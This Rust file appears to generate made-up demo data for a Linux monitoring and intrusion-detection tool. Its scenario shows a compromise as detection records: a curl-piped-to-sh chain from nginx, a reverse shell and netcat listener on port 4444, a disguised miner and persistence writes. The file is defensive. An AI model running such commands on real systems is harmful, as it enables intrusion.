//! `keye --demo`: the mockup's made-up data, for screenshots and UI work.
//!
//! The waveform is the mockup's generator. At tick 0 the newest chart
//! samples are the mockup's; each tick scrolls the charts by one sample.
//! The example IPs come from reserved documentation ranges.

use crate::history::History;
use crate::state::*;

const MIB: f64 = 1024.0 * 1024.0;
const GIB: f64 = 1024.0 * MIB;
/// Samples in each demo chart: five minutes at 1 s.
const SAMPLES: usize = 300;

/// The mockup's generator: a sum of three sines, clamped to 0.02..=1.
fn wave(i: f64, s: f64, base: f64, amp: f64) -> f64 {
    let v = base
        + amp * (0.55 * (i * 0.31 + s).sin() + 0.3 * (i * 0.87 + s * 2.3).sin() + 0.15 * (i * 2.1 + s * 5.1).sin());
    v.clamp(0.02, 1.0)
}

/// A full history whose newest `n` samples at tick 0 are the mockup's
/// `gen(n, s, base, amp)`, scaled by `scale`.
fn series(tick: u64, n: i64, s: f64, base: f64, amp: f64, scale: f64) -> History {
    let last = tick as i64 + n - 1;
    let first = last - SAMPLES as i64 + 1;
    History::from_samples((first..=last).map(|i| (wave(i as f64, s, base, amp) * scale) as f32))
}

/// Logical CPUs: a 16-core AMD part with SMT, two CCDs.
const THREADS: usize = 32;

/// Each CPU's usual load, percent.
fn base_load(cpu: usize) -> f64 {
    [6.0, 3.0, 11.0, 4.0, 2.0, 8.0, 3.0, 5.0, 24.0, 31.0, 7.0, 4.0, 9.0, 2.0, 3.0, 6.0][cpu % 16]
        * if cpu >= 16 { 0.6 } else { 1.0 }
}

/// Who keeps one CPU busy at sample `i`: the story repeats every 80
/// samples. At tick 0 the fake kernel thread is at it now; earlier the
/// build ran a long single-threaded step, and firefox had a blip.
fn hot_story(i: i64) -> Option<(usize, f64, u32, &'static str)> {
    match i.rem_euclid(80) {
        45..=70 => Some((5, 97.0 + (i % 3) as f64, 9123, "[kworker/u8:2]")),
        10..=30 => Some((12, 94.0 + (i % 4) as f64, 7720, "cargo")),
        36 => Some((3, 71.0, 3391, "firefox")),
        _ => None,
    }
}

/// CPU `cpu`'s load at sample `i`.
fn core_load(cpu: usize, i: i64) -> f64 {
    match hot_story(i) {
        Some((c, pct, ..)) if c == cpu => pct,
        _ => wave(i as f64, 1.3 * cpu as f64, base_load(cpu) / 100.0, 0.08).min(0.45) * 100.0,
    }
}

/// A disk write burst with iowait, in the same seconds: every 90 samples.
fn burst(i: i64) -> f64 {
    if (20..27).contains(&i.rem_euclid(90)) { 1.0 } else { 0.0 }
}

/// A history of `f` over absolute sample numbers, newest at tick + 59.
fn samples(tick: u64, f: impl Fn(i64) -> f64) -> History {
    let last = tick as i64 + 59;
    History::from_samples((last - SAMPLES as i64 + 1..=last).map(|i| f(i) as f32))
}

fn cpu(tick: u64) -> Cpu {
    let last = tick as i64 + 59;
    let total = |i: i64| (0..THREADS).map(|c| core_load(c, i)).sum::<f64>() / THREADS as f64;
    let core_history: Vec<History> = (0..THREADS).map(|c| samples(tick, |i| core_load(c, i))).collect();
    let cores: Vec<f32> = core_history.iter().map(|h| h.at_age(0).unwrap_or(0.0)).collect();
    let hot = (last - SAMPLES as i64 + 1..=last)
        .map(|i| {
            let cores: Vec<f32> = (0..THREADS).map(|c| core_load(c, i) as f32).collect();
            let (cpu, pct) = Hot::of(&cores, total(i) as f32)?;
            let who = hot_story(i).filter(|h| h.0 == cpu);
            Some(Hot {
                cpu: cpu as u16,
                pct,
                pid: who.map(|h| h.2),
                comm: who.map(|h| h.3.to_string()).unwrap_or_default(),
            })
        })
        .collect();
    let iowait = |i: i64| 0.2 + burst(i) * 7.5;
    let user = samples(tick, |i| total(i) * 0.7);
    let sys = samples(tick, |i| total(i) * 0.3);
    let iowait_hist = samples(tick, iowait);
    let history = samples(tick, total);
    // AMD numbers SMT siblings 16 apart, and a CCD's cores together.
    let ccd = |k: usize| (k * 8..k * 8 + 8).chain(16 + k * 8..16 + k * 8 + 8).collect::<Vec<_>>();
    Cpu {
        total: history.at_age(0).unwrap_or(0.0),
        user: user.at_age(0).unwrap_or(0.0),
        system: sys.at_age(0).unwrap_or(0.0),
        iowait: iowait_hist.at_age(0).unwrap_or(0.0),
        cores,
        freq_mhz: Some(4200),
        temp_c: Some(54.0),
        history,
        user_hist: user,
        sys_hist: sys,
        iowait_hist,
        core_history,
        topology: Topology {
            groups: vec![
                CpuGroup { label: "CCD0".into(), cpus: ccd(0) },
                CpuGroup { label: "CCD1".into(), cpus: ccd(1) },
            ],
            cores: (0..16).map(|c| vec![c, c + 16]).collect(),
        },
        hot,
    }
}

pub fn snapshot(tick: u64, clock: String) -> Snapshot {
    Snapshot {
        clock,
        host: Host {
            hostname: "devbox".into(),
            uptime_secs: 3 * 86_400 + 4 * 3600 + 17 * 60 + tick,
            load: [2.41, 1.98, 1.75],
            tasks: 412,
            running: 3,
        },
        cpu: cpu(tick),
        mem: Mem {
            total: (16.0 * GIB) as u64,
            used: (11.2 * GIB) as u64,
            cache: (3.1 * GIB) as u64,
            swap_total: (4.0 * GIB) as u64,
            swap_used: (0.6 * GIB) as u64,
            swap_out_pps: 12.0,
            history: series(tick, 30, 3.0, 0.68, 0.06, 100.0),
            cache_history: series(tick, 30, 5.0, 0.19, 0.03, 100.0),
        },
        gpu: Some(gpu(tick)),
        net: net(tick),
        disk: disk(tick),
        procs: procs(),
        alerts: alerts(),
        short: short(),
        security: security(),
        detail: None,
        flagged: None,
        containers: containers(tick),
        flatpak: flatpak(),
        agents: agents(tick),
        keye: SelfInfo {
            probes: Probes::Attached(9),
            env: Env {
                kernel: "6.12.9".into(),
                btf: true,
                euid: 0,
                caps: u64::MAX,
                unprivileged_bpf: Some("2".into()),
                exe: "/usr/bin/keye".into(),
                ebpf_built: true,
            },
            probe_notes: Vec::new(),
            cpu_pct: 0.4,
            rss: (18.0 * MIB) as u64,
            refresh_ms: 1000,
            lost: Default::default(),
        },
    }
}

fn gpu(tick: u64) -> Gpu {
    let labels = ["3D", "comp", "copy", "enc", "dec"];
    let pcts = [62.0, 34.0, 8.0, 21.0, 0.0];
    let engines = labels
        .iter()
        .zip(pcts)
        .enumerate()
        .map(|(i, (label, pct))| Engine {
            label,
            pct: Some(pct),
            history: series(tick, 12, i as f64 * 1.7, pct as f64 / 100.0, 0.25, 100.0),
        })
        .collect();
    let p = |pid, comm: &str, gfx, compute, vram: f64| GpuProc {
        pid,
        comm: comm.into(),
        gfx: Some(gfx),
        compute: Some(compute),
        vram: Some((vram * GIB) as u64),
    };
    Gpu {
        name: "RTX 4070".into(),
        temp_c: Some(61.0),
        power_w: Some(142.0),
        engines,
        vram_used: Some((7.1 * GIB) as u64),
        vram_total: Some((12.0 * GIB) as u64),
        procs: vec![
            p(4812, "blender", 58.0, 2.0, 4.2),
            p(6120, "ffmpeg", 0.0, 21.0, 0.9),
            p(2210, "Xorg", 4.0, 0.0, 0.6),
        ],
        source: "NVML".into(),
    }
}

fn net(tick: u64) -> Net {
    let m = |v: f64| v * MIB;
    let k = |v: f64| v * 1024.0;
    let enc = |text: &str, level| Some(Encryption { text: text.into(), level });
    let (ok, plain, weak) = (EncLevel::Strong, EncLevel::Plain, EncLevel::Weak);
    let c = |pid,
             comm: &str,
             proto: &str,
             (peer, remote): (&str, &str),
             cc: &str,
             (rx, tx): (f64, f64),
             enc: Option<Encryption>,
             info: Option<&str>,
             flagged| Conn {
        pid,
        comm: comm.into(),
        proto: proto.into(),
        peer: peer.into(),
        remote: remote.into(),
        cc: Some(cc.into()),
        rx_bps: rx,
        tx_bps: tx,
        // About ten minutes at this rate.
        total: ((rx + tx) * 600.0) as u64,
        enc,
        info: info.map(str::to_string),
        flagged,
    };
    let pr = |name: &str, bps| ProtoRate { name: name.into(), bps };
    let iface = |name: &str, rx: f64, tx: f64| Iface { name: name.into(), rx_bps: rx, tx_bps: tx };
    Net {
        talkers: None,
        iface: Some("eth0".into()),
        ifaces: vec![
            iface("eth0", m(12.4), m(1.8)),
            iface("wg0", k(42.0), k(9.6)),
            iface("docker0", 0.0, 0.0),
            iface("lo", k(3.1), k(3.1)),
        ],
        rx_bps: m(12.4),
        tx_bps: m(1.8),
        // Peaks 31.0 and 4.2 MB/s, as in the mockup.
        rx_hist: series(tick, 26, 1.3, 0.4, 0.45, m(31.0)),
        tx_hist: series(tick, 26, 6.2, 0.25, 0.2, m(4.2) / 0.45),
        protocols: Some(vec![
            pr("https", m(9.8)),
            pr("quic", m(1.6)),
            pr("ssh", m(1.8)),
            pr("tls", m(0.5)),
            pr("dns", k(16.0)),
            pr("other", m(0.2)),
        ]),
        conns: Some(vec![
            c(
                3391,
                "firefox",
                "https",
                ("github.com", "151.101.1.69:443"),
                "US",
                (m(5.9), m(0.1)),
                enc("TLS1.3 AES128-GCM", ok),
                Some("h2"),
                false,
            ),
            c(
                7720,
                "cargo",
                "https",
                ("static.crates.io", "151.101.2.137:443"),
                "US",
                (m(3.6), m(0.1)),
                enc("TLS1.3 AES256-GCM", ok),
                Some("http/1.1"),
                false,
            ),
            c(
                3391,
                "firefox",
                "https",
                ("www.google.com", "142.250.74.110:443"),
                "US",
                (m(1.6), k(40.0)),
                enc("TLS1.3 AES256-GCM", ok),
                Some("h2"),
                false,
            ),
            c(
                3391,
                "firefox",
                "quic",
                ("www.youtube.com", "142.250.74.46:443"),
                "DE",
                (m(0.6), k(22.0)),
                enc("TLS1.3 (QUIC)", ok),
                None,
                false,
            ),
            c(
                1890,
                "sshd",
                "ssh",
                ("10.0.0.12:52244", "10.0.0.12:52244"),
                "LAN",
                (m(0.4), m(1.2)),
                enc("SSH chacha20 mlkem768x25519", ok),
                Some("OpenSSH_9.9"),
                false,
            ),
            c(
                2455,
                "syncthing",
                "tls",
                ("10.0.0.31:22000", "10.0.0.31:22000"),
                "LAN",
                (m(0.2), m(0.3)),
                enc("TLS1.3 AES128-GCM", ok),
                Some("bep/1.0"),
                false,
            ),
            c(
                5530,
                "postgres",
                "pgsql",
                ("10.0.0.40:5432", "10.0.0.40:5432"),
                "LAN",
                (m(0.1), m(0.1)),
                enc("none (plain)", plain),
                None,
                false,
            ),
            c(
                3391,
                "firefox",
                "https",
                ("api.github.com", "140.82.114.4:443"),
                "US",
                (m(0.1), k(8.0)),
                enc("TLS1.3 CHACHA20", ok),
                Some("h2"),
                false,
            ),
            c(
                4410,
                "tunneld",
                "ssh",
                ("203.0.113.9:8443", "203.0.113.9:8443"),
                "??",
                (m(0.1), m(0.1)),
                enc("SSH aes256-gcm curve25519", ok),
                Some("OpenSSH_8.2"),
                true,
            ),
            c(
                3391,
                "firefox",
                "https",
                ("legacy.intranet", "10.0.8.20:443"),
                "LAN",
                (k(40.0), k(2.0)),
                enc("TLS1.0 3DES-CBC-SHA", weak),
                Some("http/1.1"),
                false,
            ),
            c(
                3391,
                "firefox",
                "h2c",
                ("127.0.0.1:8080", "127.0.0.1:8080"),
                "LAN",
                (k(12.0), k(4.0)),
                enc("none (loopback)", plain),
                Some("GET /api"),
                false,
            ),
            c(
                642,
                "systemd-resolved",
                "dns",
                ("1.1.1.1:53", "1.1.1.1:53"),
                "US",
                (k(12.0), k(4.0)),
                enc("none (plain DNS)", plain),
                None,
                false,
            ),
            c(
                3391,
                "firefox",
                "http",
                ("example.org", "93.184.215.14:80"),
                "US",
                (k(8.0), k(1.0)),
                enc("none (plain HTTP)", weak),
                Some("GET /"),
                false,
            ),
            c(9140, "sh", "raw", ("198.51.100.7:4444", "198.51.100.7:4444"), "??", (k(1.0), k(2.0)), None, None, true),
            c(
                9123,
                "[kworker/u8:2]",
                "stratum",
                ("203.0.113.42:3333", "203.0.113.42:3333"),
                "??",
                (k(2.0), k(1.0)),
                enc("none (plain)", plain),
                Some("mining.subscribe"),
                true,
            ),
            c(
                3391,
                "firefox",
                "https",
                ("push.services.mozilla.com", "34.107.243.93:443"),
                "US",
                (0.0, k(1.0)),
                enc("TLS1.2 ECDHE-AES128-GCM", ok),
                Some("http/1.1"),
                false,
            ),
        ]),
        flows: true,
    }
}

/// The mockup's security screen: listening ports and the DNS log.
fn security() -> Security {
    let l = |tcp, addr: &str, port, pid, process: &str, ctr: Option<&str>, age_secs, new| Listener {
        tcp,
        addr: addr.into(),
        port,
        pid: Some(pid),
        process: Some(process.into()),
        user: if port == 4444 || port == 8000 { "dev".into() } else { "root".into() },
        ctr: ctr.map(str::to_string),
        age_secs: Some(age_secs),
        new,
        exposed: !addr.starts_with("127."),
        flagged: process.starts_with("nc "),
    };
    let days = 3 * 86_400;
    let d = |time: &str,
             pid,
             process: &str,
             (query, qtype): (&str, &str),
             answer: &str,
             cc: &str,
             (flagged, note): (bool, Option<&str>)| {
        DnsEntry {
            time: time.into(),
            pid: Some(pid),
            process: process.into(),
            query: query.into(),
            qtype: qtype.into(),
            answer: answer.into(),
            cc: (cc != "-").then(|| cc.to_string()),
            flagged,
            note: note.map(str::to_string),
        }
    };
    let ok = (false, None);
    Security {
        listening: vec![
            l(true, "0.0.0.0", 22, 1890, "sshd", None, days, false),
            l(true, "0.0.0.0", 80, 812, "nginx", None, days, false),
            l(true, "0.0.0.0", 443, 812, "nginx", None, days, false),
            l(true, "172.18.0.3", 5432, 5530, "postgres", Some("db"), days, false),
            l(true, "172.18.0.4", 6379, 5602, "redis-server", Some("cache"), days, false),
            l(false, "0.0.0.0", 22000, 2455, "syncthing", None, days, false),
            l(false, "127.0.0.53", 53, 642, "systemd-resolved", None, days, false),
            l(true, "0.0.0.0", 8000, 9177, "python3 -m http.server", None, 12 * 60, true),
            l(true, "0.0.0.0", 4444, 9161, "nc -lvp 4444", None, 4 * 60, true),
        ],
        dns: Some(DnsLog {
            entries: vec![
                d("14:32:05", 3391, "firefox", ("github.com", "A"), "140.82.114.4", "US", ok),
                d("14:32:04", 7720, "cargo", ("static.crates.io", "A"), "151.101.2.137", "US", ok),
                d("14:32:01", 642, "systemd-resolve", ("ntp.ubuntu.com", "AAAA"), "2620:2d:4000::1", "GB", ok),
                d("14:31:10", 9123, "kworker/u8:2", ("pool.miner.example", "A"), "203.0.113.42", "??", (true, None)),
                d("14:25:59", 9138, "curl", ("stage.badhost.example", "A"), "198.51.100.7", "??", (true, Some("feed"))),
                d(
                    "14:25:40",
                    9136,
                    "sh",
                    ("aGVsbG8.dnslog.example", "TXT"),
                    "NXDOMAIN",
                    "-",
                    (false, Some("odd name")),
                ),
            ],
            recent: 1204,
        }),
        files: Some(vec![
            file(
                "14:30:09",
                9140,
                "sh",
                "append",
                "/var/www/.ssh/authorized_keys",
                Some("persistence-write"),
                Mark::Bad,
            ),
            file("14:26:02", 9138, "sh", "create", "/etc/cron.d/kw", Some("persistence-write"), Mark::Bad),
            file(
                "13:58:40",
                9188,
                "apt",
                "write",
                "/etc/systemd/system/multi-user.target.wants/nginx.service",
                Some("pkg"),
                Mark::Good,
            ),
            file("11:20:15", 3102, "vim", "write", "/home/dev/.bashrc", Some("(owner)"), Mark::Normal),
        ]),
        watching: vec![
            "passwd shadow sudoers authorized_keys cron".into(),
            "systemd units, shell profiles, ld.so.preload".into(),
        ],
        privilege: Some(vec![
            prv("13:58:31", 9188, "apt", "dev → root", "sudo ✓", Mark::Good),
            prv("13:40:02", 9201, "ping", "+cap_net_raw", "file caps (normal)", Mark::Normal),
            prv("14:27:44", 9150, "find", "setuid-root exec", "from www-data shell", Mark::Odd),
            prv("14:28:10", 9152, "pkexec", "www-data → root", "no sudo/su ⚠ failed", Mark::Bad),
        ]),
        setuid_today: 14,
        unexpected_uid: 1,
        sees_programs: true,
        export: ExportInfo {
            jsonl: Some(("/var/log/keye/alerts.jsonl".into(), Ok(12))),
            syslog: None,
            notify: Some(("high".into(), Ok(3))),
        },
        sandboxes: vec!["docker 3".into(), "bwrap 4 (2 flatpak)".into()],
        isolation_alerts: 3,
        kernel: vec![
            KernelRow {
                time: "14:12:44".into(),
                who: "bpftool".into(),
                what: "eBPF prog loaded".into(),
                detail: "✓ allowlisted".into(),
                mark: Mark::Good,
            },
            KernelRow {
                time: "09:02:11".into(),
                who: "modprobe".into(),
                what: "module wireguard".into(),
                detail: "signed".into(),
                mark: Mark::Normal,
            },
            KernelRow {
                time: "14:29:30".into(),
                who: "sysctl".into(),
                what: "kernel.kptr_restrict".into(),
                detail: "1→0 ⚠".into(),
                mark: Mark::Bad,
            },
        ],
        logins: Logins {
            rows: vec![
                login("13:02:41", "dev", "10.0.0.12", "LAN", "publickey", "✓ pts/1 → bash (2311)", Mark::Normal),
                login("14:20:03", "root", "203.0.113.77", "??", "password", "✗ ×23 in 60s ⚠", Mark::Bad),
                login("14:22:51", "admin", "203.0.113.77", "??", "password", "✗ ×8 (no such user)", Mark::Bad),
                login("13:58:31", "dev", "pts/1", "-", "sudo", "✓ root → apt (9188)", Mark::Normal),
                login("14:26:05", "www-data", "no login", "-", "pty spawn", "⚠ sh -i (9140) under nginx", Mark::Bad),
            ],
            active_ssh: 2,
            active_local: 0,
            ssh_users: vec!["dev".into()],
            failed_today: Some(31),
            note: None,
        },
        baseline: Some(BaselineInfo { learning: true, day: 2, days: 3, binaries: 418, ports: 37, countries: 12 }),
    }
}

fn file(time: &str, pid: u32, process: &str, op: &'static str, path: &str, note: Option<&str>, mark: Mark) -> FileRow {
    FileRow {
        time: time.into(),
        pid,
        process: process.into(),
        op,
        path: path.into(),
        note: note.map(str::to_string),
        mark,
    }
}

fn prv(time: &str, pid: u32, process: &str, change: &str, via: &str, mark: Mark) -> PrivRow {
    PrivRow { time: time.into(), pid, process: process.into(), change: change.into(), via: via.into(), mark }
}

fn login(time: &str, user: &str, from: &str, cc: &str, method: &str, result: &str, mark: Mark) -> LoginRow {
    LoginRow {
        time: time.into(),
        user: user.into(),
        from: from.into(),
        cc: (cc != "-").then(|| cc.to_string()),
        method: method.into(),
        result: result.into(),
        mark,
        pid: 0,
    }
}

fn disk(tick: u64) -> Disk {
    let dev = |name: &str, r: f64, w: f64, util, hr: History, hw: History| DiskDev {
        name: name.into(),
        read_bps: r * MIB,
        write_bps: w * MIB,
        util,
        await_ms: None,
        read_hist: hr,
        write_hist: hw,
    };
    let b = |label: &str, count| Bucket { label: label.into(), count };
    Disk {
        devices: vec![
            // Each history wanders around the device's current rate: the
            // wave's base times the scale is the rate.
            dev(
                "nvme0n1",
                84.2,
                12.0,
                41.0,
                series(tick, 24, 2.2, 0.55, 0.4, 84.2 / 0.55 * MIB),
                // With the burst the iowait shows (see `burst`).
                samples(tick, |i| wave(i as f64, 4.1, 0.2, 0.18) * 12.0 / 0.2 * MIB + burst(i) * 420.0 * MIB),
            ),
            dev(
                "sda",
                0.3,
                1.1,
                6.0,
                series(tick, 24, 0.7, 0.08, 0.06, 0.3 / 0.08 * MIB),
                series(tick, 24, 5.5, 0.12, 0.08, 1.1 / 0.12 * MIB),
            ),
        ],
        latency: Some(Latency {
            device: "nvme0n1".into(),
            p50_us: 92.0,
            p99_us: 1800.0,
            buckets: vec![
                b("1-15µs", 210),
                b("16-31µs", 1900),
                b("32-63µs", 6800),
                b("64-127µs", 8400),
                b("128-255µs", 3100),
                b("256-511µs", 640),
                b("0.5-1ms", 180),
                b("1-2ms", 41),
            ],
        }),
    }
}

fn procs() -> Procs {
    #[allow(clippy::too_many_arguments)]
    fn p(
        pid: u32,
        user: &str,
        cpu: f32,
        mem: f32,
        rss: f64,
        io: [f64; 4],
        gpu: Option<f32>,
        cmd: &str,
        ctr: Option<&str>,
        flagged: bool,
    ) -> Proc {
        Proc {
            pid,
            ppid: 1,
            uid: match user {
                "root" => 0,
                "www-data" => 33,
                "postgres" => 70,
                _ => 1000,
            },
            start: u64::from(pid) * 100,
            user: user.into(),
            cpu,
            cpu_avg: cpu,
            mem,
            rss: (rss * MIB) as u64,
            read_bps: Some(io[0] * MIB),
            write_bps: Some(io[1] * MIB),
            // Half an hour at today's rate, over what it did at start.
            read_total: Some(((io[0] * 1800.0 + f64::from(pid % 89) * 4.0) * MIB) as u64),
            write_total: Some(((io[1] * 1800.0 + f64::from(pid % 53)) * MIB) as u64),
            rx_bps: Some(io[2] * MIB),
            tx_bps: Some(io[3] * MIB),
            gpu,
            ctr: ctr.map(str::to_string),
            cmd: cmd.into(),
            comm: cmd.split_whitespace().next().unwrap_or(cmd).into(),
            state: 'S',
            threads: 1,
            flagged,
        }
    }
    let k = 1.0 / 1024.0;
    let mut list = vec![
        p(
            4812,
            "dev",
            212.4,
            18.2,
            2.9 * 1024.0,
            [1.2, 18.4, 0.0, 0.0],
            Some(58.0),
            "blender -b scene.blend -a",
            None,
            false,
        ),
        p(9123, "www-data", 98.7, 0.4, 64.0, [0.0, 0.0, 0.1, 0.1], None, "[kworker/u8:2]", None, true),
        p(7720, "dev", 96.1, 4.1, 662.0, [40.2, 6.1, 3.6, 0.1], None, "cargo build --release", Some("bw:build"), false),
        p(3391, "dev", 31.8, 9.7, 1.5 * 1024.0, [0.3, 1.1, 8.2, 0.2], Some(4.0), "firefox", None, false),
        p(
            6120,
            "dev",
            24.0,
            2.2,
            352.0,
            [22.6, 4.9, 0.0, 0.0],
            Some(21.0),
            "ffmpeg -i in.mkv -c:v h264_nvenc",
            None,
            false,
        ),
        p(2210, "root", 6.3, 1.4, 224.0, [0.0, 0.0, 0.0, 0.0], Some(4.0), "Xorg :0", None, false),
        p(9140, "www-data", 0.1, 0.0, 3.0, [0.0, 0.0, k, 2.0 * k], None, "sh -i", None, true),
        p(1890, "root", 3.2, 0.1, 12.0, [0.0, 0.1, 0.4, 1.2], None, "sshd: dev@pts/1", None, false),
        p(2455, "dev", 2.8, 0.9, 148.0, [4.1, 3.8, 0.2, 0.3], None, "syncthing serve", None, false),
        p(1022, "root", 1.9, 1.1, 176.0, [0.6, 2.2, 0.0, 0.0], None, "dockerd", None, false),
        p(5530, "postgres", 1.4, 3.3, 528.0, [6.0, 9.4, 0.1, 0.1], None, "postgres: checkpointer", Some("db"), false),
        p(8801, "dev", 0.0, 0.2, 38.0, [0.0, 0.0, 0.0, 0.0], None, "keye", None, false),
    ];
    // The ssh session started the build, the render and kEye; the shell
    // nginx spawned started the fake kernel thread.
    for p in &mut list {
        p.ppid = match p.pid {
            7720 | 6120 | 4812 | 8801 => 1890,
            9123 => 9140,
            _ => 1,
        };
    }
    Procs { list, has_io: true, has_net: true, has_gpu: true }
}

fn alerts() -> Alerts {
    let a = |time: &str,
             severity,
             pid,
             name: &str,
             technique: Option<&str>,
             source,
             reason: &str,
             allowlisted: bool,
             rule: &str| Alert {
        time: time.into(),
        epoch: 0,
        severity,
        pid,
        name: name.into(),
        rule: rule.into(),
        technique: technique.map(str::to_string),
        source,
        reason: reason.into(),
        allowlisted,
        parents: Vec::new(),
    };
    use AlertSource::*;
    use Severity::*;
    let row = |name, health, detail: &str, count: &str, at: &str, note: Option<&str>| SourceRow {
        name,
        health,
        detail: detail.into(),
        count: count.into(),
        at: at.into(),
        note: note.map(Into::into),
    };
    Alerts {
        raised: [0, 2, 4],
        list: vec![
            a(
                "14:31:52",
                High,
                9123,
                "[kworker/u8:2]",
                Some("T1036.004"),
                Local,
                "fake kernel-thread name, exe in /tmp",
                false,
                "fake-kthread",
            ),
            a(
                "14:31:20",
                High,
                9123,
                "[kworker/u8:2]",
                Some("T1496"),
                Local,
                "unknown binary at 98% CPU for 5 min",
                false,
                "miner-pattern",
            ),
            a(
                "14:30:07",
                High,
                9140,
                "sh",
                Some("T1071"),
                IpFeed,
                "198.51.100.7 found in threatfox.csv",
                false,
                "bad-ip",
            ),
            a(
                "14:30:07",
                High,
                9140,
                "sh",
                Some("T1059.004"),
                Falco,
                "Run shell untrusted (parent nginx)",
                false,
                "Run shell untrusted",
            ),
            a("14:12:44", Med, 8410, "bpftool", None, Local, "eBPF program loaded", true, "bpf-program"),
        ]
        .into_iter()
        .map(|mut x| {
            // The chain the flagged view shows for these.
            let nginx = [(812, "nginx"), (815, "nginx"), (9138, "sh")];
            let chain: &[(u32, &str)] = match x.pid {
                9123 => &[(812, "nginx"), (815, "nginx"), (9138, "sh"), (9140, "sh")],
                9140 => &nginx,
                8410 => &[(2210, "sudo")],
                _ => &[],
            };
            x.parents = chain.iter().map(|&(p, n)| (p, n.to_string())).collect();
            x
        })
        .collect(),
        sources: Sources {
            config: "~/.config/keye/keye.toml".into(),
            config_note: "loaded".into(),
            config_health: Health::Ok,
            rows: vec![
                row("local", Health::Ok, "built-in heuristics", "6 rules", "", None),
                row(
                    "falco",
                    Health::Ok,
                    "/opt/keye/rules/falco/",
                    "84 rules",
                    "09:12",
                    Some(
                        "61 on program starts, 14 on file writes, 9 on connections · 112 skipped: 64 uses k8s.ns.name",
                    ),
                ),
                row(
                    "ip-feed",
                    Health::Ok,
                    "/opt/keye/threatfox.csv",
                    "2.1k",
                    "09:12",
                    Some("2,104 addresses, networks and domains, 318 file hashes"),
                ),
                row("hash", Health::Off, "not set, skipped", "", "", None),
                row(
                    "geoip",
                    Health::Ok,
                    "/opt/keye/dbip-country.mmdb",
                    "",
                    "09:12",
                    Some("DBIP-Country-Lite, built 2026-12-01"),
                ),
            ],
            hint: None,
            falco_rules: std::sync::Arc::new(vec![
                falco_rule("Run shell untrusted", High, "start", None),
                falco_rule("Netcat Remote Code Execution in Container", Med, "start", None),
                falco_rule("Write below etc", High, "file", None),
                falco_rule("Outbound Connection to C2 Servers", Med, "net", None),
                falco_rule("Read sensitive file untrusted", Med, "", Some("only for system calls kEye does not watch")),
                falco_rule("Create Symlink Over Sensitive Files", Low, "", Some("disabled in keye.toml")),
                falco_rule("K8s Serviceaccount Created", Low, "", Some("source k8s_audit: needs a Falco plugin")),
            ]),
        },
        rules: 90,
    }
}

fn falco_rule(name: &str, severity: Severity, on: &str, skipped: Option<&str>) -> FalcoRule {
    FalcoRule { name: name.into(), severity, on: on.into(), skipped: skipped.map(Into::into) }
}

/// The flagged detail for the mockup's fake kernel thread (9123) and its
/// shell (9140).
pub fn flagged(snap: &Snapshot, pid: u32) -> Option<Flagged> {
    use AlertSource::*;
    use Severity::*;
    let p = snap.procs.list.iter().find(|p| p.pid == pid)?;
    let a = |time: &str, severity, rule: &str, technique: &str, source, reason: &str| Alert {
        time: time.into(),
        epoch: 0,
        severity,
        pid,
        name: p.cmd.clone(),
        rule: rule.into(),
        technique: Some(technique.into()),
        source,
        reason: reason.into(),
        allowlisted: false,
        parents: Vec::new(),
    };
    let ancestor = |pid, cmd: &str, exited, note: Option<&str>, this| Ancestor {
        pid,
        cmd: cmd.into(),
        exited,
        note: note.map(Into::into),
        this,
    };
    let ev = |time: &str, kind, pid, detail: &str, flag: Option<&str>| TrailRow {
        time: time.into(),
        kind,
        pid,
        detail: detail.into(),
        flag: flag.map(Into::into),
    };
    // Findings of its parent shell, shown with its own.
    let parent = |a: Alert| Alert { pid: 9140, name: "sh".into(), ..a };
    let feed = "parent 9140 talks to 198.51.100.7, found in /opt/keye/threatfox.csv";
    let shell = "nginx worker → sh -c \"curl … | sh\" → sh -i → this process";
    let (findings, ancestry) = match pid {
        9123 => (
            vec![
                a(
                    "14:31:52",
                    High,
                    "fake-kthread",
                    "T1036.004",
                    Local,
                    "name looks like a kernel thread, but it runs /tmp/.x/kw",
                ),
                a(
                    "14:26:04",
                    High,
                    "deleted-exe",
                    "T1070.004",
                    Local,
                    "started from /tmp; the file was deleted 1s later",
                ),
                a(
                    "14:31:20",
                    High,
                    "miner-pattern",
                    "T1496",
                    Local,
                    "unknown binary at 98% CPU for 5 min, port 3333 out",
                ),
                parent(a("14:30:07", High, "bad-ip", "T1071", IpFeed, feed)),
                parent(a("14:30:07", Med, "Run shell untrusted", "T1059.004", Falco, shell)),
            ],
            vec![
                ancestor(1, "systemd", false, None, false),
                ancestor(812, "nginx: master", false, None, false),
                ancestor(815, "nginx: worker", false, None, false),
                ancestor(9138, "sh -c \"curl … | sh\"", true, None, false),
                ancestor(9140, "sh -i", false, Some("⚠ shell with socket"), false),
                ancestor(9123, "[kworker/u8:2]", false, Some("⚠ this"), true),
            ],
        ),
        9140 => (
            vec![
                a(
                    "14:30:07",
                    High,
                    "bad-ip",
                    "T1071",
                    IpFeed,
                    "talks to 198.51.100.7, found in /opt/keye/threatfox.csv",
                ),
                a(
                    "14:30:07",
                    High,
                    "Run shell untrusted",
                    "T1059.004",
                    Falco,
                    "nginx worker → sh -c \"curl … | sh\" → sh -i",
                ),
            ],
            vec![
                ancestor(1, "systemd", false, None, false),
                ancestor(812, "nginx: master", false, None, false),
                ancestor(815, "nginx: worker", false, None, false),
                ancestor(9138, "sh -c \"curl … | sh\"", true, None, false),
                ancestor(9140, "sh -i", false, Some("⚠ this"), true),
            ],
        ),
        _ => return None,
    };
    let fake = pid == 9123;
    Some(Flagged {
        pid,
        alive: true,
        comm: if fake { "kw".into() } else { "sh".into() },
        user: p.user.clone(),
        uid: Some(p.uid),
        findings,
        argv0: fake.then(|| "[kworker/u8:2]".into()),
        exe: Some(if fake { "/tmp/.x/kw".into() } else { "/usr/bin/dash".into() }),
        exe_deleted: fake,
        sha256: Some(if fake {
            "3f9a0c11e4fe03e177fc85ae836eb7b6627ffccb718203c695cdcf232ad371e2".into()
        } else {
            "e1d0f0c5b8a3b7e2d6c4f9a8b1e0d3c7a6f5e4d3c2b1a09f8e7d6c5b4a39281f".into()
        }),
        sha_note: None,
        package: if fake { "not in package db".into() } else { "pacman: dash".into() },
        package_known: Some(!fake),
        hash_db: "not configured · add [hash] path to keye.toml".into(),
        hash_mark: Mark::Normal,
        caps: "none".into(),
        setuid: false,
        ancestry,
        conns: vec![
            FlaggedConn {
                pid: 9123,
                proto: "stratum".into(),
                remote: "203.0.113.42:3333".into(),
                cc: Some("??".into()),
                rx_bps: 2048.0,
                tx_bps: 1024.0,
                note: Some("⚠ mining".into()),
            },
            FlaggedConn {
                pid: 9140,
                proto: "raw".into(),
                remote: "198.51.100.7:4444".into(),
